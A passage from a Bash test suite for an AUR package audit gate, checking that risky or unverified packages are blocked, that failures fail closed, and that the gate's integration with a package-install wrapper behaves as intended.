    local out="$tmp/out.tsv" cfg="$tmp/config.yaml" rc=0
    mkdir -p "$tmp"
    cat > "$cfg" <<'EOF'
security:
  aur_audit:
    enabled: true
    block_score: 60
    max_dep_depth: 2
    cache_ttl_hours: 24
    request_timeout_seconds: 15
    trusted_domains: [github.com, gitlab.com, aur.archlinux.org, codeberg.org]
    allow:
      - demo-risky
EOF
    AUR_AUDIT_CONFIG="$cfg" AUR_AUDIT_CACHE_DIR="$tmp/cache" \
    AUR_AUDIT_REPORT_DIR="$tmp/reports" AUR_AUDIT_FIXTURE_DIR="$FIXTURES" \
        bash "$AUDIT" gate --out "$out" demo-risky \
        </dev/null >"$tmp/stdout" 2>"$tmp/stderr" || rc=$?
    assert_eq 0 "$rc" "whitelisted gate exit code"
    local pkg verdict score reason
    IFS=$'\t' read -r pkg verdict score reason < "$out"
    assert_eq "demo-risky" "$pkg" "whitelist row package"
    assert_eq "ALLOW" "$verdict" "whitelisted package emitted as ALLOW"
    assert_eq "" "$reason" "whitelisted package approved without prompt"
    local report
    report=$(find "$tmp/reports" -type f -name '*_demo-risky.json' -print -quit 2>/dev/null || true)
    assert_eq "true" "$(json_field "$(cat "$report" 2>/dev/null)" '.package == "demo-risky"')" \
        "whitelisted package still has JSON report"
}

test_gate_disabled_config_exit4() {
    local tmp="$TMP_ROOT/gate-disabled"
    local out="$tmp/out.tsv" cfg="$tmp/config.yaml" rc=0
    mkdir -p "$tmp"
    cat > "$cfg" <<'EOF'
security:
  aur_audit:
    enabled: false
EOF
    AUR_AUDIT_CONFIG="$cfg" AUR_AUDIT_CACHE_DIR="$tmp/cache" \
    AUR_AUDIT_REPORT_DIR="$tmp/reports" AUR_AUDIT_FIXTURE_DIR="$FIXTURES" \
        bash "$AUDIT" gate --out "$out" demo-safe demo-risky \
        </dev/null >"$tmp/stdout" 2>"$tmp/stderr" || rc=$?
    assert_eq 4 "$rc" "disabled config gate exit code 4 (bypass)"
    assert_eq 2 "$(wc -l < "$out")" "disabled config still writes all rows"
    assert_contains "$(cat "$out")" $'demo-risky\tALLOW\t0\t' "disabled config approves risky package"
    assert_contains "$(cat "$tmp/stderr")" "disabled" "disabled config warns"
}

test_gate_internal_error_exit3_no_tsv() {
    local tmp="$TMP_ROOT/gate-error"
    local out="$tmp/out.tsv" rc=0
    mkdir -p "$tmp"
    AUR_AUDIT_CONFIG='bad;path' AUR_AUDIT_CACHE_DIR="$tmp/cache" \
    AUR_AUDIT_REPORT_DIR="$tmp/reports" AUR_AUDIT_FIXTURE_DIR="$FIXTURES" \
        bash "$AUDIT" gate --out "$out" demo-safe demo-risky \
        </dev/null >"$tmp/stdout" 2>"$tmp/stderr" || rc=$?
    assert_eq 3 "$rc" "config parse failure gate exit code 3"
    if [[ -e "$out" ]]; then
        ASSERT_FAILED=true
        printf '    [FAIL] partial TSV written on internal error\n' >&2
    else
        printf '    [OK] no TSV written on internal error (fail-closed)\n'
    fi

    local empty_fixture="$tmp/empty-fixture" rc2=0 out2="$tmp/out2.tsv"
    mkdir -p "$empty_fixture"
    AUR_AUDIT_CACHE_DIR="$tmp/cache2" AUR_AUDIT_REPORT_DIR="$tmp/reports2" \
    AUR_AUDIT_FIXTURE_DIR="$empty_fixture" \
        bash "$AUDIT" gate --out "$out2" demo-safe \
        </dev/null >"$tmp/stdout2" 2>"$tmp/stderr2" || rc2=$?
    assert_eq 3 "$rc2" "both data sources unavailable gate exit code 3"
    if [[ -e "$out2" ]]; then
        ASSERT_FAILED=true
        printf '    [FAIL] partial TSV written when both sources unavailable\n' >&2
    else
        printf '    [OK] no TSV when both sources unavailable\n'
    fi
}

# 回归：报告目录不可写时，aur_check_one 返回 3 必须被 gate 正确传播。
# 修复前 aur_gate_audit_one 在 `if ! cmd` 中取 $? 得到 0，写出空结论行并放行。
test_gate_unwritable_report_exit3_no_tsv() {
    local tmp="$TMP_ROOT/gate-unwritable-report" rc=0
    local out="$tmp/out.tsv"
    local sentinel=$'sentinel\tALLOW\t0\t'
    mkdir -p "$tmp/cache" "$tmp/reports"
    printf '%s\n' "${sentinel}" > "$out"
    chmod 500 "$tmp/reports"
    AUR_AUDIT_FIXTURE_DIR="$FIXTURES" \
    AUR_AUDIT_CACHE_DIR="$tmp/cache" \
    AUR_AUDIT_REPORT_DIR="$tmp/reports" \
        bash "$AUDIT" gate --out "$out" demo-safe \
        </dev/null >"$tmp/stdout" 2>"$tmp/stderr" || rc=$?
    chmod 700 "$tmp/reports"

    assert_eq 3 "$rc" "gate with unwritable report dir exits 3 (fail-closed)"
    assert_eq "${sentinel}" "$(cat "$out")" "pre-existing TSV sentinel unchanged on audit failure"
    assert_contains "$(cat "$tmp/stderr")" "报告/缓存写入失败" "report write failure logged"
    if grep -q '^demo-safe[[:space:]]' "$out"; then
        ASSERT_FAILED=true
        printf '    [FAIL] failed audit still produced a TSV row for demo-safe\n' >&2
    else
        printf '    [OK] no TSV row for failed audit\n'
    fi
}

# 回归：分析器缺失（内部故障）时 gate 必须返回 3 且不写 TSV。
# 用临时副本替换 AUR_ANALYZER 指向不存在的文件，避免触碰仓库内真实分析器。
test_gate_missing_analyzer_exit3_no_tsv() {
    local tmp="$TMP_ROOT/gate-missing-analyzer" rc=0
    local out="$tmp/out.tsv"
    mkdir -p "$tmp/cache" "$tmp/reports"
    local audit_copy="$tmp/aur-audit-noanalyzer.sh"
    sed -e "s|^PROJECT_ROOT=.*|PROJECT_ROOT=\"${PROJECT_ROOT}\"|" \
        -e "s|^AUR_ANALYZER=.*|AUR_ANALYZER=\"${tmp}/no-such-analyzer.py\"|" \
        "$AUDIT" > "$audit_copy"
    chmod +x "$audit_copy"
    AUR_AUDIT_FIXTURE_DIR="$FIXTURES" \
    AUR_AUDIT_CACHE_DIR="$tmp/cache" \
    AUR_AUDIT_REPORT_DIR="$tmp/reports" \
        bash "$audit_copy" gate --out "$out" demo-safe \
        </dev/null >"$tmp/stdout" 2>"$tmp/stderr" || rc=$?

    assert_eq 3 "$rc" "gate with missing analyzer exits 3 (fail-closed)"
    if [[ -e "$out" ]]; then
        ASSERT_FAILED=true
        printf '    [FAIL] TSV written despite missing analyzer\n' >&2
    else
        printf '    [OK] no TSV written when analyzer missing\n'
    fi
    assert_contains "$(cat "$tmp/stderr")" "静态分析器执行失败" "analyzer failure logged"
}

# 回归：缓存必须在报告之后提交；报告写失败不得留下可用缓存。
test_save_outputs_report_failure_no_cache() {
    local tmp="$TMP_ROOT/save-outputs-order" rc1=0 rc2=0
    mkdir -p "$tmp/cache" "$tmp/reports"
    chmod 500 "$tmp/reports"
    AUR_AUDIT_FIXTURE_DIR="$FIXTURES" \
    AUR_AUDIT_CACHE_DIR="$tmp/cache" \
    AUR_AUDIT_REPORT_DIR="$tmp/reports" \
        bash "$AUDIT" check demo-safe --json >"$tmp/out1" 2>"$tmp/err1" || rc1=$?
    chmod 700 "$tmp/reports"
    assert_eq 3 "$rc1" "check with unwritable report dir exits 3"

    local cache_file
    cache_file=$(find "$tmp/cache" -type f -name '*.json' -print -quit 2>/dev/null || true)
    if [[ -n "${cache_file}" ]]; then
        ASSERT_FAILED=true
        printf '    [FAIL] cache committed before report: %s\n' "${cache_file}" >&2
    else
        printf '    [OK] no cache left after report write failure\n'
    fi

    # 报告目录恢复后再次运行：不得因上一轮残留缓存而静默成功且无 JSON 证据。
    AUR_AUDIT_FIXTURE_DIR="$FIXTURES" \
    AUR_AUDIT_CACHE_DIR="$tmp/cache" \
    AUR_AUDIT_REPORT_DIR="$tmp/reports" \
        bash "$AUDIT" check demo-safe --json >"$tmp/out2" 2>"$tmp/err2" || rc2=$?
    assert_eq 0 "$rc2" "second check after report dir repair exits 0"
    local report
    report=$(find "$tmp/reports" -type f -name '*_demo-safe.json' -print -quit 2>/dev/null || true)
    if [[ -n "${report}" ]] && jq -e . "${report}" >/dev/null 2>&1; then
        printf '    [OK] report regenerated; no silent stale-cache success\n'
    else
        ASSERT_FAILED=true
        printf '    [FAIL] report missing after repair; stale cache reused silently\n' >&2
    fi
}

test_gate_unknown_source_escalates() {
    local tmp="$TMP_ROOT/gate-nosrc"
    local out="$tmp/out.tsv" rc=0
    mkdir -p "$tmp"
    AUR_AUDIT_CACHE_DIR="$tmp/cache" AUR_AUDIT_REPORT_DIR="$tmp/reports" \
    AUR_AUDIT_FIXTURE_DIR="$FIXTURES" \
        bash "$AUDIT" gate --out "$out" demo-nosrc \
        </dev/null >"$tmp/stdout" 2>"$tmp/stderr" || rc=$?
    assert_eq 0 "$rc" "UNKNOWN_SOURCE gate exit code"
    local pkg verdict score reason
    IFS=$'\t' read -r pkg verdict score reason < "$out"
    assert_eq "demo-nosrc" "$pkg" "UNKNOWN_SOURCE row package"
    assert_eq "BLOCK" "$verdict" "UNKNOWN_SOURCE escalated to BLOCK"
    assert_eq "declined" "$reason" "UNKNOWN_SOURCE default denied"
}

test_gate_depth3_only_reported() {
    local tmp="$TMP_ROOT/gate-depth"
    local fixture="$tmp/fixtures" out="$tmp/out.tsv" rc=0
    local d
    mkdir -p "$fixture" "$tmp/cache" "$tmp/reports"
    for d in root mid deep deeper; do
        mkdir -p "$fixture/$d"
        printf 'pkgname=%s\npkgver=1.0\npkgrel=1\nsource=()\nsha256sums=()\n' "$d" > "$fixture/$d/PKGBUILD"
        printf '{"Name":"%s","Version":"1.0-1","NumVotes":5,"Popularity":0.5,"Maintainer":"x"}\n' "$d" \
            > "$fixture/$d.meta.json"
    done
    printf "depends=('mid')\n" >> "$fixture/root/PKGBUILD"
    printf "depends=('deep')\n" >> "$fixture/mid/PKGBUILD"
    printf "depends=('deeper')\n" >> "$fixture/deep/PKGBUILD"
    AUR_AUDIT_CACHE_DIR="$tmp/cache" AUR_AUDIT_REPORT_DIR="$tmp/reports" \
    AUR_AUDIT_FIXTURE_DIR="$fixture" \
        bash "$AUDIT" gate --out "$out" root \
        </dev/null >"$tmp/stdout" 2>"$tmp/stderr" || rc=$?
    assert_eq 0 "$rc" "depth-3 gate exit code"
    local pkg verdict score reason
    IFS=$'\t' read -r pkg verdict score reason < "$out"
    assert_eq "root" "$pkg" "depth-3 root row"
    assert_eq "" "$reason" "depth-3 dependency does not block root"
    local report
    report=$(find "$tmp/reports" -type f -name '*_root.json' -print -quit 2>/dev/null || true)
    assert_eq "true" "$(json_field "$(cat "$report" 2>/dev/null)" 'any(.findings[]?; .id == "D1" and (.evidence | contains("deeper")))')" \
        "depth-3 AUR dep only recorded as D1 finding (evidence=deeper)"
}

# --- pkg.sh 集成测试 -----------------------------------------------------------

test_pkg_sync_gate_skips_declined() {
    local d="$TMP_ROOT/pkg-sync-gate" rc=0
    mkdir -p "$d"
    printf 'demo-official 1.0-1\n' > "$d/explicit-installed"
    printf 'demo-installed 1.0-1\n' > "$d/aur-installed"
    printf 'demo-new\n' > "$d/pacman.txt"
    printf 'demo-safe\ndemo-risky\n' > "$d/aur.txt"
    pkg_make_config "$d"
    pkg_make_inventory "$d"
    pkg_make_shims "$d"

    pkg_run "$d" sync --yes </dev/null >"$d/stdout" 2>"$d/stderr" || rc=$?
    assert_eq 0 "$rc" "pkg.sh sync exit code"

    local yay_line
    yay_line=$(grep -E '^yay -S ' "$d/calls.log" || true)
    assert_contains "$yay_line" "demo-safe" "yay installs approved demo-safe"
    if [[ "$yay_line" == *demo-risky* ]]; then
        ASSERT_FAILED=true
        printf '    [FAIL] declined demo-risky was passed to yay: %s\n' "$yay_line" >&2
    else
        printf '    [OK] declined demo-risky not passed to yay\n'
    fi
    assert_contains "$(cat "$d/ops-log.md" 2>/dev/null)" \
        "aur-audit: skipped=[demo-risky]" "LOG_SUMMARY records declined AUR package"
    assert_contains "$(cat "$d/calls.log")" \
        "sudo pacman -S --needed --noconfirm demo-new" "official pacman install unchanged"
}

test_pkg_update_ignore_and_postverify() {
    local d="$TMP_ROOT/pkg-update-gate" rc=0
    mkdir -p "$d" "$d/fixtures"
    cp -a "$FIXTURES/." "$d/fixtures/"
    printf '{"Name":"demo-risky","Version":"1.0-1","NumVotes":5,"Popularity":0.5,"Maintainer":"x"}\n' \
        > "$d/fixtures/demo-risky.meta.json"
    printf '{"Name":"demo-safe","Version":"1.0-1","NumVotes":5,"Popularity":0.5,"Maintainer":"x"}\n' \
        > "$d/fixtures/demo-safe.meta.json"
    printf 'demo-installed 1.0-1\n' > "$d/explicit-installed"
    printf 'demo-safe 1.0-1\ndemo-risky 1.0-1\n' > "$d/aur-installed"
    printf 'demo-safe\ndemo-risky\n' > "$d/quq"
    printf 'demo-risky\n' > "$d/mutate"
    : > "$d/pacman.txt"
    : > "$d/aur.txt"
    pkg_make_config "$d"
    pkg_make_inventory "$d"
    pkg_make_shims "$d"
    PKG_FIXTURES="$d/fixtures" pkg_run "$d" update --yes \
        </dev/null >"$d/stdout" 2>"$d/stderr" || rc=$?

    if (( rc != 0 )); then
        printf '    [OK] update failed after post-verify (rc=%s)\n' "$rc"
    else
        ASSERT_FAILED=true
        printf '    [FAIL] update returned 0 despite post-verify failure\n' >&2
    fi
    assert_contains "$(cat "$d/stdout" "$d/stderr")" \
        "aur-audit: post-verify failed" "post-verify failure message"

    local yay_line pac_line
    yay_line=$(grep -E '^yay -Syu' "$d/calls.log" || true)
    pac_line=$(grep -E '^sudo pacman -Syu' "$d/calls.log" || true)
    assert_contains "$yay_line" "--ignore demo-risky" "yay ignores declined demo-risky"
    if [[ "$yay_line" == *"--ignore demo-safe"* ]]; then
        ASSERT_FAILED=true
        printf '    [FAIL] approved demo-safe was ignored by yay: %s\n' "$yay_line" >&2
    else
        printf '    [OK] approved demo-safe not ignored\n'
    fi
    if [[ "$pac_line" == *--ignore* ]]; then
        ASSERT_FAILED=true
        printf '    [FAIL] audit --ignore leaked into pacman -Syu: %s\n' "$pac_line" >&2
    else
        printf '    [OK] no audit --ignore passed to pacman -Syu\n'
    fi
}

test_yes_does_not_bypass_gate() {
    local d="$TMP_ROOT/pkg-yes-gate" rc=0
    mkdir -p "$d"
    printf 'demo-new 1.0-1\n' > "$d/explicit-installed"
    printf 'demo-installed 1.0-1\n' > "$d/aur-installed"
    : > "$d/pacman.txt"
    printf 'demo-risky\n' > "$d/aur.txt"
    pkg_make_config "$d"
    pkg_make_inventory "$d"
    pkg_make_shims "$d"

    printf 'y\n' | pkg_run "$d" sync --yes >"$d/stdout" 2>"$d/stderr" || rc=$?
    assert_eq 0 "$rc" "pkg.sh sync --yes exit code"
    local yay_line
    yay_line=$(grep -E '^yay -S ' "$d/calls.log" || true)
    if [[ "$yay_line" == *demo-risky* ]]; then
        ASSERT_FAILED=true
        printf '    [FAIL] --yes bypassed the gate with piped stdin: %s\n' "$yay_line" >&2
    else
        printf '    [OK] --yes still skips BLOCK package with piped stdin\n'
    fi
    assert_contains "$(cat "$d/ops-log.md" 2>/dev/null)" \
        "aur-audit: skipped=[demo-risky]" "--yes still records skipped package"

    pkg_run "$d" sync --yes </dev/null >"$d/stdout2" 2>"$d/stderr2" || rc=$?
    assert_eq 0 "$rc" "pkg.sh sync --yes (/dev/null) exit code"
    if grep -qE '^yay -S .*demo-risky' "$d/calls.log"; then
        ASSERT_FAILED=true
        printf '    [FAIL] --yes bypassed the gate with no tty\n' >&2
    else
        printf '    [OK] --yes still skips BLOCK package with no tty\n'
    fi
}

test_pkg_sync_allow_aur_risk_bypass() {
    local d="$TMP_ROOT/pkg-allow-risk" rc=0
    mkdir -p "$d"
    printf 'demo-new 1.0-1\n' > "$d/explicit-installed"
    printf 'demo-installed 1.0-1\n' > "$d/aur-installed"
    : > "$d/pacman.txt"
    printf 'demo-risky\n' > "$d/aur.txt"
    pkg_make_config "$d"
    pkg_make_inventory "$d"
    pkg_make_shims "$d"

    pkg_run "$d" sync --yes --allow-aur-risk </dev/null >"$d/stdout" 2>"$d/stderr" || rc=$?
    assert_eq 0 "$rc" "pkg.sh sync --allow-aur-risk exit code"
    assert_contains "$(grep -E '^yay -S ' "$d/calls.log" || true)" \
        "demo-risky" "--allow-aur-risk installs the risky package"
    assert_contains "$(cat "$d/stdout")" "allow-aur-risk" "--allow-aur-risk logs a WARN"
    if grep -q 'aur-audit: skipped=' "$d/ops-log.md" 2>/dev/null; then
        ASSERT_FAILED=true
        printf '    [FAIL] bypass should not record skipped packages\n' >&2
    else
        printf '    [OK] bypass records no skipped packages\n'
    fi
}

test_pkg_sync_gate_failure_fail_closed() {
    local d="$TMP_ROOT/pkg-sync-error" rc=0
    mkdir -p "$d"
    printf 'demo-official 1.0-1\n' > "$d/explicit-installed"
    printf 'demo-installed 1.0-1\n' > "$d/aur-installed"
    printf 'demo-new\n' > "$d/pacman.txt"
    printf 'demo-safe\ndemo-risky\n' > "$d/aur.txt"
    pkg_make_config "$d"
    pkg_make_inventory "$d"
    pkg_make_shims "$d"

    PKG_AUDIT_CONFIG='bad;path' pkg_run "$d" sync --yes \
        </dev/null >"$d/stdout" 2>"$d/stderr" || rc=$?
    assert_eq 0 "$rc" "pkg.sh sync exit code stays 0 on auditor failure"
    if grep -qE '^yay -S ' "$d/calls.log"; then
        ASSERT_FAILED=true
        printf '    [FAIL] AUR install proceeded after gate failure\n' >&2
    else
        printf '    [OK] all AUR installs skipped on gate failure\n'
    fi
    assert_contains "$(cat "$d/stdout" "$d/stderr")" "ERROR" "auditor failure logged as ERROR"
    assert_contains "$(cat "$d/calls.log")" \
        "sudo pacman -S --needed --noconfirm demo-new" "official pacman install proceeds"
    assert_contains "$(cat "$d/ops-log.md" 2>/dev/null)" \
        "aur-audit: skipped=[demo-risky,demo-safe]" "all AUR packages recorded as skipped"
}

# 回归：真实闸门因报告写入失败而故障，pkg.sh sync 不得把包交给 yay。
test_pkg_sync_unwritable_report_fail_closed() {
    local d="$TMP_ROOT/pkg-sync-unwritable-report" rc=0
    mkdir -p "$d" "$d/reports"
    printf 'demo-installed 1.0-1\n' > "$d/explicit-installed"
    printf 'demo-installed 1.0-1\n' > "$d/aur-installed"
    : > "$d/pacman.txt"
    printf 'demo-safe\n' > "$d/aur.txt"
    pkg_make_config "$d"
    pkg_make_inventory "$d"
    pkg_make_shims "$d"

    chmod 500 "$d/reports"
    pkg_run "$d" sync --yes </dev/null >"$d/stdout" 2>"$d/stderr" || rc=$?
    chmod 700 "$d/reports"

    assert_eq 0 "$rc" "pkg.sh sync exit code on auditor failure"
    if grep -qE '^yay -S ' "$d/calls.log"; then
        ASSERT_FAILED=true
        printf '    [FAIL] AUR install proceeded after report write failure\n' >&2
    else
        printf '    [OK] no yay -S after report write failure\n'
    fi
    assert_contains "$(cat "$d/ops-log.md" 2>/dev/null)" \
        "aur-audit: skipped=[demo-safe]" "failed package recorded as skipped"
    assert_contains "$(cat "$d/stdout" "$d/stderr")" "ERROR" "auditor failure logged as ERROR"
}

# 回归：TSV 行必须带非空 pkg/score 与合法 verdict；空 reason 不再是唯一放行条件。
test_pkg_consumer_rejects_invalid_tsv_rows() {
    local d="$TMP_ROOT/pkg-consumer-invalid-tsv" rc=0
    mkdir -p "$d"
    printf 'demo-installed 1.0-1\n' > "$d/explicit-installed"
    printf 'demo-installed 1.0-1\n' > "$d/aur-installed"
    : > "$d/pacman.txt"
    printf 'goodpkg\nbad-verdict\nbad-score\nbad-enum\n' > "$d/aur.txt"
    pkg_make_config "$d"
    pkg_make_inventory "$d"
    pkg_make_shims "$d"

    local fake_gate="$d/fake-gate.sh" pkg_copy="$d/pkg-fakegate.sh"
    cat > "$fake_gate" <<'EOF'
#!/usr/bin/env bash
set -euo pipefail
out=""
while (( $# > 0 )); do
    case "$1" in
        --out) out="$2"; shift 2 ;;
        *) shift ;;
    esac
done
[[ -n "${out}" ]] || exit 2
{
    printf 'goodpkg\tALLOW\t10\t\n'
    printf 'bad-verdict\t\t10\t\n'
    printf 'bad-score\tALLOW\t\t\n'
    printf 'bad-enum\tMAYBE\t10\t\n'
} > "${out}"
exit 0
EOF
    chmod +x "$fake_gate"
    sed -e "s|^PROJECT_ROOT=.*|PROJECT_ROOT=\"${PROJECT_ROOT}\"|" \
        -e "s|^AUR_AUDIT_BIN=.*|AUR_AUDIT_BIN=\"${fake_gate}\"|" \
        "${PROJECT_ROOT}/scripts/pkg.sh" > "$pkg_copy"
    chmod +x "$pkg_copy"

    PKG_BIN="$pkg_copy" pkg_run "$d" sync --yes </dev/null >"$d/stdout" 2>"$d/stderr" || rc=$?
    assert_eq 0 "$rc" "pkg.sh sync with malformed TSV rows exits 0"
    local yay_line p
    yay_line=$(grep -E '^yay -S ' "$d/calls.log" || true)
    assert_contains "$yay_line" "goodpkg" "valid row still approved"
    for p in bad-verdict bad-score bad-enum; do
        if [[ "$yay_line" == *"${p}"* ]]; then
            ASSERT_FAILED=true
            printf '    [FAIL] invalid TSV row approved for %s\n' "$p" >&2
        else
            printf '    [OK] invalid TSV row skipped for %s\n' "$p"
        fi
    done
    assert_contains "$(cat "$d/ops-log.md" 2>/dev/null)" \
        "aur-audit: skipped=[bad-verdict,bad-score,bad-enum]" \
        "invalid TSV rows recorded as skipped"
    assert_contains "$(cat "$d/stdout" "$d/stderr")" "TSV 行无效" \
        "invalid TSV rows logged as ERROR"
}

# 回归：被拒绝的 AUR 包若没有旧版本记录，post-verify 必须 fail-closed。
test_pkg_update_missing_old_version_fails_closed() {
    local d="$TMP_ROOT/pkg-update-noold" rc=0
    mkdir -p "$d"
    printf 'demo-installed 1.0-1\n' > "$d/explicit-installed"
    printf 'demo-safe 1.0-1\n' > "$d/aur-installed"
    printf 'demo-safe\n' > "$d/quq"
    : > "$d/version-demo-safe"    # pacman -Q 返回空版本
    : > "$d/pacman.txt"
    : > "$d/aur.txt"
    pkg_make_config "$d"
    pkg_make_inventory "$d"
    pkg_make_shims "$d"

    PKG_AUDIT_CONFIG='bad;path' pkg_run "$d" update --yes \
        </dev/null >"$d/stdout" 2>"$d/stderr" || rc=$?
    if (( rc != 0 )); then
        printf '    [OK] update fails closed when old version missing (rc=%s)\n' "$rc"
    else
        ASSERT_FAILED=true
        printf '    [FAIL] update returned 0 with missing old version\n' >&2
    fi
    assert_contains "$(cat "$d/stdout" "$d/stderr")" \
        "post-verify 缺少旧版本记录" "missing old version logged as ERROR"
    assert_contains "$(cat "$d/ops-log.md" 2>/dev/null)" \
        "aur-audit: post-verify failed" "LOG_SUMMARY marks post-verify failure"
}

test_pkg_update_gate_failure_fail_closed() {
    local d="$TMP_ROOT/pkg-update-error" rc=0
    mkdir -p "$d" "$d/fixtures"
    cp -a "$FIXTURES/." "$d/fixtures/"
    printf '{"Name":"demo-risky","Version":"1.0-1","NumVotes":5,"Popularity":0.5,"Maintainer":"x"}\n' \
        > "$d/fixtures/demo-risky.meta.json"
    printf '{"Name":"demo-safe","Version":"1.0-1","NumVotes":5,"Popularity":0.5,"Maintainer":"x"}\n' \
        > "$d/fixtures/demo-safe.meta.json"
    printf 'demo-installed 1.0-1\n' > "$d/explicit-installed"
    printf 'demo-safe 1.0-1\ndemo-risky 1.0-1\n' > "$d/aur-installed"
    printf 'demo-safe\ndemo-risky\n' > "$d/quq"
    : > "$d/pacman.txt"
    : > "$d/aur.txt"
    pkg_make_config "$d"
    pkg_make_inventory "$d"
    pkg_make_shims "$d"

    PKG_AUDIT_CONFIG='bad;path' PKG_FIXTURES="$d/fixtures" pkg_run "$d" update --yes \
        </dev/null >"$d/stdout" 2>"$d/stderr" || rc=$?
    assert_eq 0 "$rc" "update exit stays 0 on auditor failure"
    local yay_line pac_line
    yay_line=$(grep -E '^yay -Syu' "$d/calls.log" || true)
    pac_line=$(grep -E '^sudo pacman -Syu' "$d/calls.log" || true)
    assert_contains "$yay_line" "--ignore demo-risky" "all AUR upgrades ignored on gate failure"
    assert_contains "$yay_line" "--ignore demo-safe" "all AUR upgrades ignored (safe too)"
    if [[ "$pac_line" == *--ignore* ]]; then
        ASSERT_FAILED=true
        printf '    [FAIL] gate --ignore leaked into pacman -Syu\n' >&2
    else
        printf '    [OK] pacman -Syu unaffected by gate failure\n'
    fi
    assert_contains "$(cat "$d/stdout" "$d/stderr")" "ERROR" "auditor failure logged as ERROR"
    assert_contains "$(cat "$d/ops-log.md" 2>/dev/null)" \
        "aur-audit: gate failed" "LOG_SUMMARY marks gate failure"
}

test_pkg_sync_disabled_config_bypass() {
    local d="$TMP_ROOT/pkg-sync-disabled" rc=0
    mkdir -p "$d"
    printf 'demo-official 1.0-1\n' > "$d/explicit-installed"
    printf 'demo-installed 1.0-1\n' > "$d/aur-installed"
    : > "$d/pacman.txt"
    printf 'demo-risky\n' > "$d/aur.txt"
    pkg_make_config "$d"
    pkg_make_inventory "$d"
    pkg_make_shims "$d"
    cat > "$d/disabled.yaml" <<'EOF'
security:
  aur_audit:
    enabled: false
EOF

    PKG_AUDIT_CONFIG="$d/disabled.yaml" pkg_run "$d" sync --yes \
        </dev/null >"$d/stdout" 2>"$d/stderr" || rc=$?
    assert_eq 0 "$rc" "disabled config sync exit code"
    assert_contains "$(grep -E '^yay -S ' "$d/calls.log" || true)" \
        "demo-risky" "disabled config bypasses gate"
    assert_contains "$(cat "$d/stdout" "$d/stderr")" "disabled" "disabled config logs WARN"
    if grep -q 'aur-audit: skipped=' "$d/ops-log.md" 2>/dev/null; then
        ASSERT_FAILED=true
        printf '    [FAIL] disabled config recorded skipped packages\n' >&2
    else
        printf '    [OK] disabled config records no skipped packages\n'
    fi
}

test_config_section_present() {
    local cfg out rc key
    local -a keys=(
        enabled
        block_score
        max_dep_depth
        cache_ttl_hours
        request_timeout_seconds
        trusted_domains
        allow
    )
    local -A expected actual
    expected=(
        [enabled]=true
        [block_score]=60
        [max_dep_depth]=2
        [cache_ttl_hours]=24
        [request_timeout_seconds]=15
        # trusted_domains 允许本机增补厂商域名，下面单独按“包含必需默认域名”校验
        [allow]='[]'
    )

    for cfg in "$PROJECT_ROOT/inventory/local.yaml.example" "$PROJECT_ROOT/inventory/local.yaml"; do
        if [[ ! -f "$cfg" ]]; then
            ASSERT_FAILED=true
            printf '    [FAIL] inventory file missing: %s\n' "$cfg" >&2
            continue
        fi

        rc=0
        out=$(python3 -c '
import json, sys, yaml

with open(sys.argv[1], encoding="utf-8") as fh:
    doc = yaml.safe_load(fh) or {}
audit = (doc.get("security") or {}).get("aur_audit")
if not isinstance(audit, dict):
    print("MISSING")
    sys.exit(0)
keys = (
    "enabled", "block_score", "max_dep_depth", "cache_ttl_hours",
    "request_timeout_seconds", "trusted_domains", "allow",
)
for key in keys:
    print("%s=%s" % (key, json.dumps(audit.get(key), separators=(",", ":"))))
' "$cfg") || rc=$?
        assert_eq 0 "$rc" "python3 yaml parse rc (${cfg##*/})"
        if [[ "$out" == "MISSING" ]]; then
            ASSERT_FAILED=true
            printf '    [FAIL] security.aur_audit missing in %s\n' "${cfg##*/}" >&2
            continue
        fi

        actual=()
        while IFS='=' read -r key value; do
            [[ -n "$key" ]] && actual["$key"]="$value"
        done <<< "$out"

        for key in "${keys[@]}"; do
            if [[ "$key" == "trusted_domains" ]]; then
                local d has
                for d in github.com gitlab.com aur.archlinux.org codeberg.org; do
                    has=$(python3 -c '
import json, sys
print("true" if sys.argv[2] in json.loads(sys.argv[1]) else "false")
' "${actual[$key]:-[]}" "$d") || has=false
                    assert_eq "true" "$has" \
                        "security.aur_audit.trusted_domains contains ${d} (${cfg##*/})"
                done
            else
                assert_eq "${expected[$key]}" "${actual[$key]:-<missing>}" \
                    "security.aur_audit.${key} (${cfg##*/})"
            fi
        done
    done
}

# --- 运行 ---------------------------------------------------------------------

filters=("$@")
should_run() {
    local name="$1" f
    (( ${#filters[@]} == 0 )) && return 0
    for f in "${filters[@]}"; do
        [[ "$name" == *"$f"* ]] && return 0
    done
    return 1
}

printf '========================================\n'
printf ' AUR 静态分析器测试\n'
printf '========================================\n'

if should_run test_pkg_sync_gate_skips_declined; then
    run_test test_pkg_sync_gate_skips_declined test_pkg_sync_gate_skips_declined
fi

if should_run test_pkg_update_ignore_and_postverify; then
    run_test test_pkg_update_ignore_and_postverify test_pkg_update_ignore_and_postverify
fi

if should_run test_yes_does_not_bypass_gate; then
    run_test test_yes_does_not_bypass_gate test_yes_does_not_bypass_gate
fi

if should_run test_pkg_sync_allow_aur_risk_bypass; then
    run_test test_pkg_sync_allow_aur_risk_bypass test_pkg_sync_allow_aur_risk_bypass
fi

if should_run test_pkg_sync_gate_failure_fail_closed; then
    run_test test_pkg_sync_gate_failure_fail_closed test_pkg_sync_gate_failure_fail_closed
fi

if should_run test_pkg_update_gate_failure_fail_closed; then
    run_test test_pkg_update_gate_failure_fail_closed test_pkg_update_gate_failure_fail_closed
fi

if should_run test_pkg_sync_unwritable_report_fail_closed; then
    run_test test_pkg_sync_unwritable_report_fail_closed test_pkg_sync_unwritable_report_fail_closed
fi

if should_run test_pkg_consumer_rejects_invalid_tsv_rows; then
    run_test test_pkg_consumer_rejects_invalid_tsv_rows test_pkg_consumer_rejects_invalid_tsv_rows
fi

if should_run test_pkg_update_missing_old_version_fails_closed; then
    run_test test_pkg_update_missing_old_version_fails_closed test_pkg_update_missing_old_version_fails_closed
fi

if should_run test_pkg_sync_disabled_config_bypass; then
    run_test test_pkg_sync_disabled_config_bypass test_pkg_sync_disabled_config_bypass
fi

if should_run test_gate_tsv_and_default_deny; then
    run_test test_gate_tsv_and_default_deny test_gate_tsv_and_default_deny
fi

if should_run test_gate_recursive_deps; then
    run_test test_gate_recursive_deps test_gate_recursive_deps
fi

if should_run test_gate_rejects_bad_pkgname; then
    run_test test_gate_rejects_bad_pkgname test_gate_rejects_bad_pkgname
fi

if should_run test_gate_yes_does_not_bypass; then
    run_test test_gate_yes_does_not_bypass test_gate_yes_does_not_bypass
fi

if should_run test_gate_whitelist_reports_without_prompt; then
    run_test test_gate_whitelist_reports_without_prompt test_gate_whitelist_reports_without_prompt
